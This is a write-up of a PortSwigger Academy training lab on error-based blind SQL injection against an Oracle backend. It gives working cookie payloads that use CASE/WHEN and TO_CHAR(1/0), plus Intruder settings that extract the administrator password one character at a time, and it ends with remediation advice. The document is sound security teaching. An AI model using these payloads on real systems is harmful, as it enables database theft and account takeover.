# Lab: Blind SQL injection with conditional errors
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-error-based-sql-injection/sql-injection/blind/lab-conditional-errors)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (Blind / Error-based)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection

---

## Lab Description
This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie. The results of the SQL query are not returned. We need to retrieve `username` and `password` from the `users` table to log in to the `administrator` account.

---

> [!NOTE]
> **Tooling Note:**  
> In this write-up, I am using **[opentrap](https://opentrap.github.io/opentrap/)** (an open-source project inspired by Burp Suite) to leverage its Intruder capabilities without the heavy request-throttling imposed by Burp Suite Community Edition.  
> You can effortlessly follow along using **Burp Suite Professional**, the **Turbo Intruder** extension, or by writing your own automation script (a ready-to-use Python script is provided in Section 3 of this document).

> [!IMPORTANT]
> **Database Note (Oracle SQL):**  
> All SQL payloads in this write-up are tailored for **Oracle Database** (e.g., requiring `FROM dual`, `TO_CHAR(1/0)`, and `SUBSTR()`). Other database engines such as MySQL, PostgreSQL, or Microsoft SQL Server use different syntax.  
> **How to fingerprint Oracle:** You can quickly confirm an Oracle backend by querying the built-in `dual` dummy table (e.g., `'||(SELECT '' FROM dual)||'`). If the request returns `200 OK` with `FROM dual` but triggers `500 Internal Server Error` without it, the backend is Oracle.

---

## 1. Analysis

- **Vulnerable Parameter:** `TrackingId` cookie (sent via `Cookie: TrackingId=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT TrackingId FROM tracking WHERE TrackingId = '<COOKIE_VALUE>';
  ```
- **Detection & Oracle Behavior:**
  - The application queries the tracking database on every request containing the `TrackingId` cookie.
  - Query results are never printed in the HTML response, but the server returns an error page if the `TrackingId` query fails.

By appending arbitrary boolean expressions inside a `CASE / WHEN` query to the cookie value, we can extract data from the database one bit at a time based solely on whether an error message (`500 Internal Server Error`) appears in the response.

---

## 2. Exploitation

### Step 1: Verifying the injection point & confirming the Boolean Oracle
First, we test standard true and false conditions to see whether the application reflects query results through different page content.

- **Testing TRUE condition:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+1=1--+-; session=...
  ```

  ![Step 1](images/step1_1.png)

- **Testing FALSE condition:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+1=2--+-; session=...
  ```


![Step 1](images/step1_2.png)

  - **Result:** Both query responses return HTTP 200, and there is no difference between them. Therefore, we cannot use Boolean conditions to exploit this vulnerability.

---


### Step 2: Verifying whether Error-based can be used with `CASE/WHEN` syntax of Oracle
Because standard Boolean payloads produce identical HTTP 200 responses, we shift to an error-based method. By embedding a division-by-zero (`TO_CHAR(1/0)`) inside an Oracle `CASE/WHEN` statement, we can test whether unhandled database errors trigger a distinct server response.

- **Testing FALSE condition (not trigger Error):**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+(SELECT+CASE+WHEN+(1=2)+THEN+TO_CHAR(1/0)+ELSE+'a'+END+FROM+dual)='a'--+-; session=...
  ```
  - **Result:** Returns `200 OK` with no difference.

  ![Step 2](images/step2_1.png)

- **Testing TRUE condition (trigger Error):**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+(SELECT+CASE+WHEN+(1=1)+THEN+TO_CHAR(1/0)+ELSE+'a'+END+FROM+dual)='a'--+-; session=...
  ```
  - **Result:** This query response returns `500 Internal Server Error` because the `CASE/WHEN` clause is triggered. 

$\Rightarrow$ This confirms that the `TrackingId` cookie is concatenated directly into the backend query without sanitization. Because unhandled SQL exceptions reliably trigger an HTTP 500 response, we can use this error state as our inference oracle.

![Step 2](images/step2_2.png)

---

### Step 3: Confirming the existence of the `users` table and `administrator` account
Before investing time into brute-forcing data, we check whether our anticipated target table (`users`) and account (`administrator`) actually exist in the database.

- **Payload:**
  ```sql
  xyz'+OR+(SELECT+CASE+WHEN+((SELECT+'x'+FROM+users+WHERE+username='administrator')='x')+THEN+TO_CHAR(1/0)+ELSE+'a'+END+FROM+dual)='a'--+-
  ```
- **Request:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+(SELECT+CASE+WHEN+((SELECT+'x'+FROM+users+WHERE+username='administrator')='x')+THEN+TO_CHAR(1/0)+ELSE+'a'+END+FROM+dual)='a'--+-; session=...
  ```
- **Result:** The server returns `500 Internal Server Error` (`TO_CHAR(1/0)` was executed). This proves that a table named `users` exists and contains an account with `username = 'administrator'`.

![Step 3](images/step3.png)

---

### Step 4: Determining the password length
Next, we determine how many characters long the administrator's password is. This tells us the exact boundary for the character-by-character extraction step.

- **Payload:**
  ```sql
  xyz'+OR+(SELECT+CASE+WHEN+((SELECT+LENGTH(password)+FROM+users+WHERE+username='administrator')=§1§)+THEN+TO_CHAR(1/0)+ELSE+'a'+END+FROM+DUAL)='a'--+-
  ```
- **Intruder / Opentrap Configuration:**
  - **Attack Type:** `Sniper`
  - **Payload Marker:** Set on the comparison integer (`§1§`).
  - **Payload Options:** Numbers from `1` to `100`, step `1`.
  - **Detect:** Sort the responses list by `Status`. We can observe that the response corresponding to length 20 has `500` status.

- **Result:** Payload 20 returns `500 Internal Server Error`, while others return `200 OK`.  
  $\Rightarrow$ The administrator's password is confirmed to be exactly **20 characters** long.

![Step 4](images/step4.png)

---

### Step 5: Extracting the password character by character
With the password length established, we iterate through each position (from 1 to 20) and test against alphanumeric characters using the `SUBSTR()` function.

- **Payload:**
  ```sql
  xyz'+OR+(SELECT+CASE+WHEN+((SELECT+SUBSTR(password,§1§,1)+FROM+users+WHERE+username='administrator')='§a§')+THEN+TO_CHAR(1/0)+ELSE+'a'+END+FROM+DUAL)='a'--+-
  ```
- **Intruder / Opentrap Configuration:**
  - **Attack Type:** `Cluster Bomb`
  - **Payload 1 (Character Index):** Numbers from `1` to `20`, step `1`.
  - **Payload 2 (Candidate Character):** Alphanumeric character set (`a-z`, `0-9`) (the lab hints that the password consists solely of lowercase alphanumeric characters).
  - **Detect:** Exactly 20 payloads trigger `500 Internal Server Error`.

- **Result:** Sort the responses table by `Status`. Payload `20` stands out with an HTTP `500` status code while all other lengths return `200 OK`. The reconstructed password for this lab instance is `0r0rw1n7amkearb7piby`.

![Step 5](images/step5.png)

---

### Step 6: Logging in as the administrator
With the extracted password `0r0rw1n7amkearb7piby`:
1. Navigate to the `/login` endpoint.
2. Submit the username `administrator` alongside the recovered password.
3. The application authenticates our session with administrative privileges, and the lab banner updates to **Solved**.

![Step 6](images/step6.png)

---

## 3. Automation Script
For those who do not have access to Burp Suite Professional or prefer command-line automation over GUI tools like Opentrap, a complete Python exploit script is provided in the [`script/`](script/) directory:
- **File:** [`script/exploit.py`](script/exploit.py)
- **Description:** Automates Conditional Error Oracle verification, dynamically determines the administrator's password length, and extracts each character using error-based blind SQL injection with live console feedback.

![Script result](images/script.png)

---

## 4. Impact
- **Sensitive Data Exfiltration:** Even without in-band output or any difference between TRUE/FALSE boolean logic, an attacker can extract confidential information based on triggered database errors.
- **Administrative Account Compromise:** By retrieving password hashes or plaintext credentials from the database, attackers can gain full unauthorized control over the web application.

---

## 5. Remediation
- **Parameterized Queries (Prepared Statements):** Bind all user input using query parameters instead of joining strings directly into SQL queries. This rule applies to cookies and HTTP headers just as much as form fields, ensuring the database treats incoming data strictly as literal values rather than executable commands.
- **Strict Input Validation:** Enforce an allowlist or regex format check on the `TrackingId` cookie to drop malformed requests containing unexpected characters before they reach the database.
- **Principle of Least Privilege:** Restrict the web application database account to only the tables it requires. An analytics tracking feature should never have read access to sensitive tables like `users`.
